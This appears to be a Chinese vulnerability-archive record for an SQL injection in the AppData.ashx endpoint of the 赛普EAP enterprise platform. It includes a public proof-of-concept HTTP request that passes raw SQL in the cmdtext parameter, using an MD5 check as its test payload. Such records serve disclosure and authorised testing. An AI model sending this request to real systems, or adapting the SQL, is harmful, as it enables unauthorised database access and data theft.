---
title: 赛普EAP企业适配管理平台 AppData.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 赛普EAP企业适配管理平台
published: '2025-12-26'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2004395140973727744
biupoc_url: https://poc.biu.life/ti/JqlQXCLYDBP13U2V8P_T8J9JlptR5f6Wx7zYEQjSBAIs5B1E4Psm1OVlISgvAw0P2wtuPpa2BggisSkQtWc-lMX-8TQAt7cARohoaa3ZtfPUX6odGUXRzYU
references:
- https://bdziyi.com/61492/
- https://ddpoc.com/DVB-2025-10482.html
- https://www.ddpoc.com/DVB-2025-10544.html
- https://www.gm7.org/archives/28113
- https://github.com/tanjiti/sec_profile/blob/main/README_202512.md
- http://wiki.tidesec.com/log
- https://zone.ci/secarticles/wx/477802.html
---

# 赛普EAP企业适配管理平台 AppData.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JqlQXCLYDBP13U2V8P_T8J9JlptR5f6Wx7zYEQjSBAIs5B1E4Psm1OVlISgvAw0P2wtuPpa2BggisSkQtWc-lMX-8TQAt7cARohoaa3ZtfPUX6odGUXRzYU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：赛普EAP企业适配管理平台
- **收录日期**：2025-12-26
- **PoC 状态**：Public

## 描述

赛普EAP企业适配管理平台 AppData.ashx SQL注入漏洞

## PoC

```http
POST /IDWebSoft/AppData.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

action=GetDataTableByText&cmdtext=SELECT sys.fn_sqlvarbasetostr(HASHBYTES('MD5','76033'));
```

独立文件：[`pocs/2025/2025_赛普eap企业适配管理平台-appdata-ashx-sql注入漏洞.http`](../../pocs/2025/2025_赛普eap企业适配管理平台-appdata-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2004395140973727744
- https://bdziyi.com/61492/
- https://ddpoc.com/DVB-2025-10482.html
- https://www.ddpoc.com/DVB-2025-10544.html
- https://www.gm7.org/archives/28113
- https://github.com/tanjiti/sec_profile/blob/main/README_202512.md
- http://wiki.tidesec.com/log
- https://zone.ci/secarticles/wx/477802.html
